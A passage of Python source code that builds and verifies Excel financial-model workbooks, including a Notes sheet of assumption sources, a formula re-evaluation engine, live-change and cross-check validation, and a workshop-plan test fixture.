        hb.fill = PatternFill("solid", fgColor=BASE_FILL)
        hb.font = Font(name=FONT, size=9, bold=True, color=INK)
    if base_col_idx is not None:
        hb = ws.cell(row=SENS_HDR_ROW, column=first_grid_col + base_col_idx)
        hb.fill = PatternFill("solid", fgColor=BASE_FILL)
        hb.font = Font(name=FONT, size=9, bold=True, color=INK)

    end = SENS_FIRST_ROW + n_rows + 1
    put_text(ws, end, 1, (
        "Each cell recomputes the whole model with those two assumptions replaced. "
        "Every other assumption still comes from the Assumptions sheet, so this table moves "
        "when you edit anything there. The grid shows what the answer becomes at each pair of "
        "inputs. It says nothing about how likely any of them are."
    )).font = Font(name=FONT, size=9, italic=True, color=MUTED)

    ws.column_dimensions["A"].width = 16
    ws.column_dimensions["B"].width = 26
    for j in range(n_cols):
        ws.column_dimensions[get_column_letter(first_grid_col + j)].width = 15
    ws.freeze_panes = f"C{SENS_FIRST_ROW}"
    ws.sheet_view.showGridLines = False
    paint_canvas(ws, end, first_grid_col + n_cols - 1)
    page_setup(ws)
    return out.name


def write_notes(wb, m: Model, lay: Layout, stamp: str) -> None:
    ws = wb.create_sheet("Notes")
    title_block(ws, m.title + " - Notes and sources",
                "Where every assumption came from, and what has not been checked.", 5)
    r = 5
    put_text(ws, r, 1, f"Built {stamp} from spec file {m.spec_name}.").font = Font(
        name=FONT, size=9, color=MUTED)
    r += 2

    def section(title: str) -> int:
        nonlocal r
        c = put_text(ws, r, 1, title)
        c.font = Font(name=FONT, size=11, bold=True, color=INK)
        c.border = UNDER
        for col in range(2, 7):
            ws.cell(row=r, column=col).border = UNDER
        r += 1
        return r

    section("Assumption sources")
    header_row(ws, r, ["Assumption", "Value", "Unit", "Where it came from", "Confidence", "How often it changes"])
    r += 1
    for a in m.assumptions:
        put_text(ws, r, 1, a.label).font = Font(name=FONT, size=9, color=INK)
        if a.is_text:
            vc = put_text(ws, r, 2, a.value)
        else:
            vc = ws.cell(row=r, column=2, value=a.value)
        if not a.is_text and a.fmt:
            vc.number_format = money_format(m, a.fmt)
        put_text(ws, r, 3, a.unit)
        sc = put_text(ws, r, 4, a.source or "UNSOURCED - not checked against anything")
        put_text(ws, r, 5, a.confidence)
        put_text(ws, r, 6, a.changes)
        for col in range(2, 7):
            ws.cell(row=r, column=col).font = Font(name=FONT, size=9, color=MUTED)
        ws.cell(row=r, column=4).alignment = Alignment(wrap_text=True, vertical="top")
        if not a.sourced:
            sc.font = Font(name=FONT, size=9, bold=True, color=WARN_TEXT)
            sc.fill = PatternFill("solid", fgColor=WARN_FILL)
        r += 1
    r += 1

    unsourced = [a for a in m.assumptions if not a.sourced]
    section("Assumptions with no source")
    if unsourced:
        put_text(ws, r, 1, (
            f"Supplied without a source: {len(unsourced)}. Listed below, shaded "
            "amber on the Assumptions sheet, and carrying a cell comment. Confirm each one "
            "before this model informs a decision.")).font = Font(name=FONT, size=9, color=WARN_TEXT)
        r += 1
        for a in unsourced:
            put_text(ws, r, 1, "UNSOURCED: " + a.label).font = Font(
                name=FONT, size=9, bold=True, color=WARN_TEXT)
            put_text(ws, r, 4, f"value as entered: {a.value} {a.unit}".strip()).font = Font(
                name=FONT, size=9, color=MUTED)
            r += 1
    else:
        put_text(ws, r, 1, "Every assumption carries a source.").font = Font(
            name=FONT, size=9, color=MUTED)
        r += 1
    r += 1

    section("Cross-checks: what this model asserts can all be true at once")
    if m.checks:
        put_text(ws, r, 1, (
            "Each line below is a quantity this model can arrive at two ways. Both derivations "
            "are live formulas on the Calculation sheet, so the comparison holds after any "
            "assumption changes.")).font = Font(name=FONT, size=9, color=MUTED)
        r += 1
        header_row(ws, r, ["Quantity", "Derived as", "Stated as", "Which one drives the model"])
        r += 1
        for cc in m.checks:
            put_text(ws, r, 1, cc.label).font = Font(name=FONT, size=9, bold=True, color=INK)
            put_text(ws, r, 2, cc.derived.formula).font = Font(
                name="Courier New", size=9, color=MUTED)
            put_text(ws, r, 3, cc.stated.formula).font = Font(
                name="Courier New", size=9, color=MUTED)
            put_text(ws, r, 4, cc.resolution or "Agreed when built; no decision was needed.").font = \
                Font(name=FONT, size=9, color=INK)
            ws.cell(row=r, column=4).alignment = Alignment(wrap_text=True, vertical="top")
            r += 1
    else:
        put_text(ws, r, 1, (
            "None declared. This model does not assert that any quantity in it can be derived "
            "two ways, so nothing here has been tested for contradiction.")).font = Font(
            name=FONT, size=9, color=WARN_TEXT if not m.checks_declared else MUTED)
        r += 1
    r += 1

    section("Structural numbers allowed in formulas")
    grid_note = (
        " The Sensitivity sheet carries the arithmetic that builds the grid itself"
        + (", including the (1+move) that applies each percentage step"
           if any(m.sens[ax].get("values") is None for ax in ("rows", "cols")) else "")
        + "; that is mechanics of the table, not a figure in the model.")
    if m.structural:
        put_text(ws, r, 1, (
            "These literals were declared as structural and may appear inside a formula: ["
            + ", ".join(fmt_num(s) for s in m.structural)
            + "]. No other number is typed into any formula on the Calculation sheet."
            + grid_note)).font = Font(name=FONT, size=9, color=MUTED)
    else:
        put_text(ws, r, 1, (
            "No literal numbers appear in any formula on the Calculation sheet."
            + grid_note)).font = Font(name=FONT, size=9, color=MUTED)
    r += 2

    section("Formulas as written")
    header_row(ws, r, ["Line", "Formula", "First period", "Unit"])
    r += 1
    for line in m.lines + m.outputs:
        put_text(ws, r, 1, line.label).font = Font(name=FONT, size=9, color=INK)
        put_text(ws, r, 2, line.formula).font = Font(name="Courier New", size=9, color=MUTED)
        put_text(ws, r, 3, line.first_formula or "").font = Font(
            name="Courier New", size=9, color=MUTED)
        put_text(ws, r, 4, line.unit).font = Font(name=FONT, size=9, color=MUTED)
        r += 1
    r += 1

    if m.notes:
        section("Notes from the interview")
        for chunk in str(m.notes).splitlines():
            put_text(ws, r, 1, chunk).font = Font(name=FONT, size=9, color=INK)
            r += 1
        r += 1

    bri, bci = base_indices(m)
    centre_check = (
        "5. Open the Sensitivity sheet and confirm the boxed centre cell equals the Base case shown above it. If it does not, the grid is computing a different model."
        if bri is not None and bci is not None else
        "5. Open the Sensitivity sheet. Its two axes never both sit at the values entered on the Assumptions sheet, so this grid has no boxed centre cell to check against the Base case. Add the entered value as a point on each axis and rebuild if you want that check.")

    section("Before you rely on this model")
    put_text(ws, r, 1, (
        "Checks 1, 2, 3 and 5 are about the spreadsheet and belong to whoever built it; the build "
        "performed check 2 on this file before it was handed over and printed what moved. Checks "
        "4 and 6 are about whether the numbers deserve trust, and only the person whose decision "
        "this informs can make them. Check 7 is for everyone.")).font = Font(
        name=FONT, size=9, italic=True, color=MUTED)
    r += 1
    for text in [
        "1. Click a cell in the middle of the Calculation sheet, under one of the period headings. The formula bar along the top should show a formula starting with '='. A typed number there means this is a table, not a model.",
        "2. Change one assumption on the Assumptions sheet - a blue cell - and watch the outputs at the foot of the Calculation sheet move. Change one that is not a sensitivity axis and the whole grid moves with them. Do this again after any edit of your own. If nothing moves, stop.",
        "3. Look at the first column of every row that grows out of the period before it. That first cell should be the opening figure that was given, not one period of growth already applied. An off-by-one hides there: the row still looks smooth, every total stays plausible, and the model is out by one period.",
        "4. Read the amber rows above. An unsourced assumption is someone's memory, not a fact, and only you can say whether it is close enough to decide on.",
        centre_check,
        "6. Read the cross-check block at the foot of the Calculation sheet. An empty block means no quantity in this model was tested for contradiction: every assumption can be sourced, confidently rated and honestly labelled, and the set can still be one that cannot all be true at once.",
        "7. A model that opens without an error has not been validated. Only checks 1 to 6 above validate anything.",
    ]:
        put_text(ws, r, 1, text).font = Font(name=FONT, size=9, color=INK)
        r += 1

    ws.column_dimensions["A"].width = 46
    ws.column_dimensions["B"].width = 40
    ws.column_dimensions["C"].width = 28
    ws.column_dimensions["D"].width = 40
    ws.column_dimensions["E"].width = 14
    ws.column_dimensions["F"].width = 20
    ws.sheet_view.showGridLines = False
    paint_canvas(ws, r, 6)
    page_setup(ws)


def build_workbook(m: Model, out_path: Path) -> Layout:
    lay = Layout(m)
    stamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    wb = openpyxl.Workbook()
    write_assumptions(wb, m, lay, stamp)
    write_calculation(wb, m, lay)
    write_sensitivity(wb, m, lay)
    write_notes(wb, m, lay, stamp)
    wb.calculation.fullCalcOnLoad = True
    # docProps survives sheet deletion, so it is sanitised too
    wb.properties.title = inert(m.title).lstrip("=+@-\t\r").strip()
    wb.properties.creator = "Model builder"
    wb.properties.lastModifiedBy = "Model builder"
    try:
        out_path.parent.mkdir(parents=True, exist_ok=True)
        wb.save(out_path)
    except OSError as exc:
        die(f"could not write {out_path}: {exc}")
    return lay


# --------------------------------------------------------------------------
# independent evaluation of the SAVED file (used by --verify)
# --------------------------------------------------------------------------

XL_TOKEN = re.compile(
    r"\s*(?:(?P<sheet>'[^']+'|[A-Za-z_][A-Za-z0-9_.]*)!(?P<sref>\$?[A-Z]{1,3}\$?[0-9]{1,7})"
    r"|(?P<ref>\$?[A-Z]{1,3}\$?[0-9]{1,7})(?![A-Za-z0-9_])"
    r"|(?P<num>[0-9]+\.?[0-9]*(?:[eE][-+]?[0-9]+)?)"
    r"|(?P<name>[A-Za-z_][A-Za-z0-9_]*)"
    r"|(?P<op>[-+*/^(),:]))"
)


def excel_round(value: float, digits: int) -> float:
    """ROUND() as Excel computes it, which is not how Python's round() computes it.

    Two differences, and each one certifies a number the saved workbook will not
    reproduce. Python rounds halves to even, so round(2.5) is 2 where Excel says 3.
    And Python rounds the binary double, so round(2.675, 2) is 2.67 where Excel says
    2.68. Excel rounds halves away from zero, on the decimal the number prints as
    rather than on its binary approximation, so that is what this does: read the
    value at the 15 significant digits Excel carries, then round half away from zero.
    """
    with decimal.localcontext() as ctx:
        ctx.prec = 400            # wide enough that quantize() is exact for any double
        try:
            return float(decimal.Decimal("%.15g" % value).quantize(
                decimal.Decimal(1).scaleb(-digits), rounding=decimal.ROUND_HALF_UP))
        except (decimal.InvalidOperation, decimal.Overflow, ValueError):
            # asked to round further out than the number reaches, or handed an
            # infinity: either way the rounding cannot move it
            return float(value)


class SheetEval:
    """A miniature recalculation engine that reads formulas back out of the file."""

    def __init__(self, wb):
        self.wb = wb
        self.cache: dict[tuple[str, str], float] = {}
        self.stack: list[tuple[str, str]] = []
        self.numbers_seen: list[tuple[str, str, float]] = []

    def cell_value(self, sheet: str, ref: str) -> float:
        key = (sheet, ref.replace("$", ""))
        if key in self.cache:
            return self.cache[key]
        if key in self.stack:
            raise AssertionError(f"circular reference at {sheet}!{ref}")
        raw = self.wb[sheet][key[1]].value
        self.stack.append(key)
        try:
            if raw is None:
                val = 0.0
            elif isinstance(raw, str) and raw.startswith("="):
                val = self.eval_formula(sheet, key[1], raw[1:])
            elif isinstance(raw, (int, float)):
                val = float(raw)
            else:
                raise AssertionError(f"{sheet}!{key[1]} holds text {raw!r} where a number was expected")
        finally:
            self.stack.pop()
        self.cache[key] = val
        return val

    def eval_formula(self, sheet: str, ref: str, body: str) -> float:
        # re-entrant: evaluating a reference recurses back into this method
        saved = (getattr(self, "toks", None), getattr(self, "pos", 0), getattr(self, "sheet", None))
        try:
            self.toks = self._lex(sheet, ref, body)
            self.pos = 0
            self.sheet = sheet
            val = self._expr()
            if self.pos != len(self.toks):
                raise AssertionError(f"{sheet}!{ref}: could not fully parse {body!r}")
            return val
        finally:
            self.toks, self.pos, self.sheet = saved

    def _lex(self, sheet: str, ref: str, body: str):
        toks = []
        pos = 0
        while pos < len(body):
            if body[pos].isspace():
                pos += 1
                continue
            m = XL_TOKEN.match(body, pos)
            if not m or m.end() == pos:
                raise AssertionError(f"{sheet}!{ref}: unreadable formula near {body[pos:pos + 12]!r}")
            pos = m.end()
            if m.group("sheet"):
                toks.append(("cell", (m.group("sheet").strip("'"), m.group("sref"))))
            elif m.group("ref"):
                toks.append(("cell", (sheet, m.group("ref"))))
            elif m.group("num"):
                toks.append(("num", float(m.group("num"))))
                self.numbers_seen.append((sheet, ref, float(m.group("num"))))
            elif m.group("name"):
                toks.append(("name", m.group("name")))
            else:
                toks.append(("op", m.group("op")))
        return toks

    def _peek(self):
        return self.toks[self.pos] if self.pos < len(self.toks) else (None, None)

    def _expr(self):
        val = self._term()
        while self._peek()[1] in ("+", "-") and self._peek()[0] == "op":
            op = self.toks[self.pos][1]
            self.pos += 1
            rhs = self._term()
            val = val + rhs if op == "+" else val - rhs
        return val

    def _term(self):
        val = self._unary()
        while self._peek()[1] in ("*", "/") and self._peek()[0] == "op":
            op = self.toks[self.pos][1]
            self.pos += 1
            rhs = self._unary()
            if op == "/":
                if rhs == 0:
                    raise SpecError(
                        f"{self.sheet}: this model divides by zero, because an assumption on the "
                        "Assumptions sheet is 0 (or a calculation row evaluates to 0). Excel would "
                        "show #DIV/0! in that cell and in every cell downstream of it. Fix the "
                        "assumption, or guard the divisor, for example max(divisor, floor).")
                val = val / rhs
            else:
                val = val * rhs
        return val

    def _unary(self):
        if self._peek() == ("op", "-"):
            self.pos += 1
            return -self._unary()
        if self._peek() == ("op", "+"):
            self.pos += 1
            return self._unary()
        return self._power()

    def _power(self):
        val = self._primary()
        if self._peek() == ("op", "^"):
            self.pos += 1
            rhs = self._unary()
            try:
                out = val ** rhs
            except (OverflowError, ZeroDivisionError, ValueError):
                raise SpecError(
                    f"{self.sheet}: {val} ^ {rhs} does not produce a number Excel can hold. "
                    "Check the exponent: it is usually a percentage entered as a whole number.")
            if isinstance(out, complex):
                raise SpecError(
                    f"{self.sheet}: {val} ^ {rhs} is a fractional power of a negative number, "
                    "which Excel reports as #NUM!. Guard the base with max().")
            return out
        return val

    def _primary(self):
        kind, val = self._peek()
        self.pos += 1
        if kind == "num":
            return val
        if kind == "cell":
            return self.cell_value(val[0], val[1])
        if kind == "name":
            if self._peek() == ("op", "("):
                self.pos += 1
                args = self._args()
                return self._call(val.upper(), args)
            dn = self.wb.defined_names.get(val)
            if dn is None:
                raise AssertionError(f"formula uses undefined name {val!r}")
            sheet, sref = dn.attr_text.split("!", 1)
            return self.cell_value(sheet.strip("'"), sref)
        if (kind, val) == ("op", "("):
            inner = self._expr()
            if self._peek() != ("op", ")"):
                raise AssertionError("unbalanced parentheses in formula")
            self.pos += 1
            return inner
        raise AssertionError(f"unexpected token {val!r} in formula")

    def _args(self):
        args = []
        if self._peek() == ("op", ")"):
            self.pos += 1
            return args
        while True:
            start = self.pos
            val = self._expr()
            if self._peek() == ("op", ":"):
                self.pos += 1
                _ = self._expr()
                a = self.toks[start][1]
                b = self.toks[self.pos - 1][1]
                args.append(("range", a, b))
            else:
                args.append(("scalar", val))
            nxt = self._peek()
            self.pos += 1
            if nxt == ("op", ")"):
                return args
            if nxt != ("op", ","):
                raise AssertionError("bad argument list in formula")

    def _expand_range(self, a, b):
        from openpyxl.utils import coordinate_to_tuple
        sheet = a[0]
        r1, c1 = coordinate_to_tuple(a[1].replace("$", ""))
        r2, c2 = coordinate_to_tuple(b[1].replace("$", ""))
        vals = []
        for r in range(min(r1, r2), max(r1, r2) + 1):
            for c in range(min(c1, c2), max(c1, c2) + 1):
                vals.append(self.cell_value(sheet, f"{get_column_letter(c)}{r}"))
        return vals

    def _call(self, fname, args):
        flat = []
        for a in args:
            if a[0] == "range":
                flat.extend(self._expand_range(a[1], a[2]))
            else:
                flat.append(a[1])
        if fname == "SUM":
            return sum(flat)
        if fname == "AVERAGE":
            return sum(flat) / len(flat)
        if fname == "MIN":
            return min(flat)
        if fname == "MAX":
            return max(flat)
        if fname == "ABS":
            return abs(flat[0])
        if fname == "ROUND":
            return excel_round(flat[0], int(flat[1]) if len(flat) > 1 else 0)
        raise AssertionError(f"formula uses unsupported function {fname}()")


# --------------------------------------------------------------------------
# summary
# --------------------------------------------------------------------------

def evaluate_artifact(m: Model, lay: Layout, path: Path) -> dict:
    """Reopen the saved file and evaluate it. Every failure here is loud.

    Returns {'outputs': {name: value}, 'grid': [[...]], 'centre': float|None}.
    """
    wb = openpyxl.load_workbook(path)
    ev = SheetEval(wb)
    outs: dict[str, float] = {}
    for out in m.outputs:
        outs[out.name] = ev.cell_value("Calculation", f"{lay.letter(0)}{out.row}")

    checks = check_results(m, lay, ev)

    grid: list[list[float]] = []
    centre = None
    ws_s = wb["Sensitivity"]
    n_rows = len(m.sens["rows"].get("values") or m.sens["rows"].get("pct"))
    n_cols = len(m.sens["cols"].get("values") or m.sens["cols"].get("pct"))
    for i in range(n_rows):
        row_out = []
        for j in range(n_cols):
            coord = ws_s.cell(row=SENS_FIRST_ROW + i, column=3 + j).coordinate
            row_out.append(ev.cell_value("Sensitivity", coord))
        grid.append(row_out)
    bri, bci = base_indices(m)
    if bri is not None and bci is not None:
        centre = grid[bri][bci]
        base = outs[as_str(m.sens["output"])]
        if not near(centre, base, 1e-7):
            raise SpecError(
                f"the centre of the sensitivity grid evaluates to {centre:,.6f} but the base case "
                f"on the Calculation sheet is {base:,.6f}. The grid is computing a different "
                "model; the workbook was not written.")

    # A grid that is arithmetically live and numerically flat. Both axes read by the
    # output (that is checked before anything is written) and every cell still the same
    # number: something between them absorbs the movement, usually a max() or min() floor
    # that binds across the whole range. The file is not wrong, but the table shows the
    # reader nothing, and nothing else here would say so.
    flat = [v for row in grid for v in row]
    if flat and all(near(v, flat[0], 1e-9) for v in flat):
        m.warnings.append(
            f"every cell of the sensitivity grid evaluates to the same number ({show(flat[0])}), "
            "so the table varies nothing. The two axes do feed the output, so something between "
            "them is absorbing the movement -- usually a max() or min() floor that binds across "
            "the whole range, or axis points too close together to matter. Widen the axis points, "
            "grid an output upstream of the floor, or tell the user the answer does not move here "
            "and drop the table's claim to be an analysis.")
    return {"outputs": outs, "grid": grid, "centre": centre, "checks": checks}


def live_check(m: Model, lay: Layout, path: Path, result: dict) -> dict | None:
    """Notes-sheet check 2, performed on the saved file before it is handed over.

    Change one assumption, confirm the outputs and the sensitivity grid move with it.
    A person does this by opening the workbook and typing in a cell; an assistant with no
    spreadsheet application cannot, and check 2 is then the one check on the Notes sheet
    that nobody performs. This does it on the staged copy: the value is changed in memory,
    the file on disk is never touched.

    Preference goes to an assumption that is NOT a sensitivity axis, because that is the
    stronger half of the check -- it moves the whole grid rather than re-centring an axis.

    Not every assumption an output reads can move it, and that is often correct rather than
    broken: a ratio, a margin or a multiple divides two figures that both scale with the
    same driver, so headcount cancels out of `fees/cost` exactly as it should. The candidate
    list is drawn from the output's own dependency set, so "the row that connects them is
    missing" cannot be the explanation -- a path always exists. When the first candidate
    leaves the headline where it was, this moves on to one that does move it, so the line
    handed over is evidence the workbook is live rather than a non-event. The warning is
    kept for the case where nothing moves at all: the first candidate is stuck AND the two
    axes leave every cell of the grid on the same number, which is a headline pinned by a
    floor and is worth saying out loud.
    """
    axes = {as_str(m.sens[ax]["assumption"]) for ax in ("rows", "cols")}
    out_name = as_str(m.sens["output"])
    out = m.by_name(out_name)
    grid_deps = assumptions_behind(m, out)
    candidates = [a for a in m.assumptions
                  if not a.is_text and a.name in grid_deps and a.name not in axes]
    off_axis = bool(candidates)
    if not candidates:
        candidates = [a for a in m.assumptions if not a.is_text and a.name in grid_deps]
    if not candidates:
        return None

    before = result["outputs"].get(out_name)
    grid_before = result["grid"][0][0] if result["grid"] and result["grid"][0] else None

    def nudge(cand):
        """Change one assumption in a copy held in memory and re-evaluate. Never saved."""
        to = float(cand.value) * 1.1 if float(cand.value) != 0.0 else 1.0
        wb = openpyxl.load_workbook(path)
        wb["Assumptions"].cell(row=cand.row, column=2, value=to)
        ev = SheetEval(wb)
        got = ev.cell_value("Calculation", f"{lay.letter(0)}{out.row}")
        grid_got = None
        if grid_before is not None:
            coord = wb["Sensitivity"].cell(row=SENS_FIRST_ROW, column=3).coordinate
            grid_got = ev.cell_value("Sensitivity", coord)
        return to, got, grid_got

    first = candidates[0]
    try:
        moved_to, after, grid_after = nudge(first)
    except (AssertionError, SpecError, ZeroDivisionError, ValueError) as exc:
        return {"name": first.name, "label": first.label, "error": str(exc)}

    a = first
    first_stuck = before is not None and near(after, before, 1e-9)
    if first_stuck:
        for cand in candidates[1:]:
            try:
                to2, after2, grid2 = nudge(cand)
            except (AssertionError, SpecError, ZeroDivisionError, ValueError):
                continue
            if before is not None and not near(after2, before, 1e-9):
                a, moved_to, after, grid_after = cand, to2, after2, grid2
                break

    res = {"name": a.name, "label": a.label, "unit": a.unit,
           "off_axis": off_axis and a.name not in axes,
           "from": float(a.value), "to": moved_to, "before": before, "after": after,
           "moved": before is not None and not near(after, before, 1e-9),
           "grid_moved": grid_before is not None and grid_after is not None
           and not near(grid_after, grid_before, 1e-9)}
    cells = [v for row in result["grid"] for v in row]
    grid_flat = bool(cells) and all(near(v, cells[0], 1e-9) for v in cells)
    if first_stuck and grid_flat:
        m.warnings.append(
            f"changing {first.name!r} by 10 percent does not move {out_name!r} at all "
            f"({show(before)} either way), and neither do the two sensitivity axes: every "
            "cell of the grid is that same number. Something on the path is absorbing the "
            "movement, usually a max() or min() floor that binds across the whole range, so "
            "check 2 on the Notes sheet -- change an assumption and watch the outputs move -- "
            "has nothing to show. Confirm with the user that the headline is meant to be "
            "pinned there before handing the workbook over.")
    return res


def check_results(m: Model, lay: Layout, ev) -> list[dict]:
    """Read both derivations of every cross-check out of the saved file and compare.

    A gap wider than the check's tolerance stops the build. Assumptions that are each
    sourced, each confidently rated and honestly labelled can still be a set that
    cannot all be true at once, and that is the failure no other check here catches.
    """
    results: list[dict] = []
    for cc in m.checks:
        d = ev.cell_value("Calculation", f"{lay.letter(0)}{cc.row}")
        s = ev.cell_value("Calculation", f"{lay.letter(1)}{cc.row}")
        scale = max(abs(d), abs(s))
        rel = 0.0 if scale == 0 else abs(d - s) / scale
        results.append({"label": cc.label, "derived": d, "stated": s, "gap": d - s,
                        "relative": rel, "tolerance": cc.tolerance,
                        "resolution": cc.resolution, "within": rel <= cc.tolerance})
        if rel > cc.tolerance and not cc.resolution:
            raise SpecError(
                f"cross-check {cc.label!r} does not reconcile: this model derives "
                f"{show(d)} and the source states {show(s)}, a {rel * 100:,.1f} percent gap "
                f"(the difference measured against the larger of the two figures, {show(scale)}) "
                f"against a tolerance of {cc.tolerance * 100:,.4g} percent. Both cannot be true, "
                "and every one of them is sourced, so no other check here will catch it. Take the "
                "gap back to the user, agree which of the two is the input and which is the "
                "consequence, correct the losing assumption or drop it, and record the decision "
                "in `resolution:` on this cross-check. The workbook was not written.")
    return results


def base_indices(m: Model):
    def idx(spec, a):
        vals = spec.get("values")
        pct = spec.get("pct")
        seq = vals if vals is not None else pct
        for k, v in enumerate(seq):
            if (vals is None and float(v) == 0.0) or (vals is not None and float(v) == float(a.value)):
                return k
        return None
    return (idx(m.sens["rows"], m.by_name(as_str(m.sens["rows"]["assumption"]))),
            idx(m.sens["cols"], m.by_name(as_str(m.sens["cols"]["assumption"]))))


def show(val: float) -> str:
    return f"{val:,.0f}" if abs(val) >= 1000 else (
        f"{val:,.2f}" if abs(val) >= 1 else f"{val:,.4f}")


def summarise(m: Model, lay: Layout, out_path: Path, result: dict, written: bool = True) -> None:
    if written:
        print(f"Model written: {out_path}")
    else:
        print(f"Spec checked: {m.spec_name}. It builds and evaluates. No file was written "
              "(--check); rerun with --out PATH.xlsx to keep the workbook.")
    print(f"  sheets       : Assumptions, Calculation, Sensitivity, Notes")
    print(f"  assumptions  : {len(m.assumptions)} named cells")
    print(f"  calculation  : {len(m.lines)} rows x {lay.n_cols} period(s), all formulas")
    print(f"  outputs      : {len(m.outputs)}")
    print("  base case (computed from the saved formulas):")
    for out in m.outputs:
        print(f"    {out.label}: {show(result['outputs'][out.name])} {out.unit}".rstrip())
    flat = [v for row in result["grid"] for v in row]
    if flat:
        print(f"  sensitivity  : {len(result['grid'])} x {len(result['grid'][0])} live grid, "
              f"range {show(min(flat))} to {show(max(flat))}")
        if result["centre"] is not None:
            print(f"                 boxed centre cell = base case ({show(result['centre'])}), checked")
        if m.grid_chars:
            print(f"                 each grid cell inlines the whole model: {m.grid_chars:,} "
                  f"characters of the 8,000 allowed"
                  + ("" if m.grid_chars < 6000 else
                     " -- close to the ceiling; a longer model or a deeper output will be refused"))
    live = result.get("live")
    if live and not live.get("error"):
        head = m.by_name(as_str(m.sens["output"]))
        moved = (f"{head.label} moved from {show(live['before'])} to {show(live['after'])}"
                 + (", and the grid moved with it" if live["grid_moved"] else "")
                 if live["moved"] else f"{head.label} did not move")
        print(f"  live check   : {live['label']} changed from {show(live['from'])} to "
              f"{show(live['to'])} in a scratch copy and {moved}")
        print("                 (Notes sheet check 2, performed on the saved file; the file "
              "handed over is unchanged)")
    for res in result.get("checks", []):
        print(f"  cross-check  : {res['label']}")
        print(f"                 derived {show(res['derived'])}, stated {show(res['stated'])}, "
              f"{res['relative'] * 100:,.1f} percent apart (against the larger of the two), "
              f"tolerance {res['tolerance'] * 100:,.4g} percent")
        if not res["within"]:
            print("                 wider than that tolerance, and carried on the workbook with "
                  f"the decision recorded: {res['resolution']}")
    unsourced = [a.name for a in m.assumptions if not a.sourced]
    if unsourced:
        print("  UNSOURCED (flagged amber in the workbook and listed on Notes): "
              + ", ".join(unsourced))
    for w in m.warnings:
        print(f"  warning: {w}")


# --------------------------------------------------------------------------
# verify
# --------------------------------------------------------------------------

FIXTURE = {
    "model": {
        "title": "Workshop programme, four-year plan",
        "currency": "USD",
        "periods": ["Year 1", "Year 2", "Year 3", "Year 4"],
    },
    "structural_literals": [1],
    "assumptions": [
        {"name": "attendees_year1", "label": "Attendees in year 1", "value": 40,
         "unit": "people", "source": "2025 registration log", "confidence": "high",
         "changes": "annually", "format": "integer"},
        {"name": "fee_per_attendee", "label": "Fee per attendee", "value": 1500,
         "unit": "USD", "source": "2026 published price list", "confidence": "high",
         "changes": "annually", "format": "money"},
        {"name": "attendee_growth", "label": "Attendee growth per year", "value": 0.10,
         "unit": "percent", "source": "", "confidence": "low",
         "changes": "annually", "format": "percent"},
        {"name": "cost_per_attendee", "label": "Variable cost per attendee", "value": 400,
         "unit": "USD", "source": "Caterer quote, May 2026", "confidence": "low",
         "changes": "quarterly", "format": "money"},
        {"name": "fixed_cost_per_year", "label": "Fixed cost per year", "value": 25000,
         "unit": "USD", "source": "Venue lease plus staff budget", "confidence": "medium",
         "changes": "annually", "format": "money"},
        {"name": "budgeted_revenue_year1", "label": "Year 1 revenue in the approved budget",
         "value": 60000, "unit": "USD", "source": "2026 approved budget, line 4",
         "confidence": "high", "changes": "annually", "format": "money"},
    ],
    "calculations": [
        {"name": "attendees", "label": "Attendees", "unit": "people", "format": "number",
         "first_formula": "attendees_year1", "formula": "prev(attendees)*(1+attendee_growth)"},
        {"name": "revenue", "label": "Revenue", "unit": "USD", "format": "money",
         "formula": "attendees*fee_per_attendee"},
        {"name": "variable_cost", "label": "Variable cost", "unit": "USD", "format": "money",
         "formula": "attendees*cost_per_attendee"},
        {"name": "fixed_cost", "label": "Fixed cost", "unit": "USD", "format": "money",
         "formula": "fixed_cost_per_year"},
        {"name": "profit", "label": "Profit", "unit": "USD", "format": "money",
         "formula": "revenue-variable_cost-fixed_cost"},
    ],
    "outputs": [
        {"name": "total_profit", "label": "Total profit over four years", "unit": "USD",
         "format": "money", "formula": "sum(profit)"},
        {"name": "final_attendees", "label": "Attendees in the final year", "unit": "people",
         "format": "number", "formula": "last(attendees)"},
        {"name": "margin_year1", "label": "Profit margin, year 1", "unit": "percent",
         "format": "percent", "formula": "first(profit)/first(revenue)"},
    ],
    "cross_checks": [
        {"label": "Year 1 revenue: the attendee build-up against the approved budget",
         "derived": "first(revenue)", "stated": "budgeted_revenue_year1",
         "unit": "USD", "format": "money", "tolerance": 0.02,
         "resolution": "The attendee build-up is the input; the budget line agrees with it."},
    ],
    "sensitivity": {
        "output": "total_profit",
        "rows": {"assumption": "attendee_growth", "values": [0.0, 0.05, 0.10, 0.15, 0.20]},
        "cols": {"assumption": "cost_per_attendee", "pct": [-25, -12.5, 0, 12.5, 25]},
    },
    "notes": "Fixture used by --verify.",
}


DEBT_DOC = SKILL_ROOT / "references" / "spec-format.md"
DEBT_MARK = "<!-- verified-block: debt -->"
BREAKEVEN_MARK = "<!-- verified-block: breakeven -->"
BREAKEVEN_ANSWER = 4.0        # months of top-up the block on that page documents


def doc_block_spec(mark: str) -> dict:
    """A spec block lifted out of references/spec-format.md by its marker.

    --verify builds these blocks out of the documentation itself, so a spec that is
    copied from that page and does not run is a red build here, not a surprise for
    whoever copied it.
    """
    text = DEBT_DOC.read_text(encoding="utf-8")
    if mark not in text:
        raise AssertionError(f"{DEBT_DOC.name} no longer carries the marker {mark}")
    tail = text.split(mark, 1)[1]
    m = re.match(r"\s*```yaml\n(.*?)\n```", tail, re.S)
    if not m:
        raise AssertionError(
            f"{DEBT_DOC.name}: the marker {mark} is not followed by a ```yaml block")
    return yaml.load(m.group(1), Loader=_StrictLoader)


def debt_block_spec() -> dict:
    """The interest-only-then-amortising block exactly as references/spec-format.md ships it."""
    return doc_block_spec(DEBT_MARK)


def expected_debt_case(a: dict, n_periods: int) -> dict:
    """Closed form for the debt block, written independently of the builder.

    Annual periods, monthly compounding, interest-only for io_years and then a fresh
    amortisation schedule over amort_years.
    """
    i = a["interest_rate"] / 12.0
    loan = a["purchase_price"] * a["ltv"]
    io_pmt = loan * a["interest_rate"]
    amort_pmt = loan * i / (1 - (1 + i) ** (-12 * a["amort_years"])) * 12
    noi, bal, ds = [], [], []
    balance = loan
    for t in range(1, n_periods + 1):
        gpr = a["units"] * a["rent_per_unit_month"] * 12 * (1 + a["rent_growth"]) ** (t - 1)
        noi.append(gpr * (1 - a["vacancy"]) * (1 - a["opex_ratio"]))
        if t <= a["io_years"]:
            ds.append(io_pmt)
        else:
            ds.append(amort_pmt)
            balance = balance * (1 + i) ** 12 - (amort_pmt / 12) * ((1 + i) ** 12 - 1) / i
        bal.append(balance)
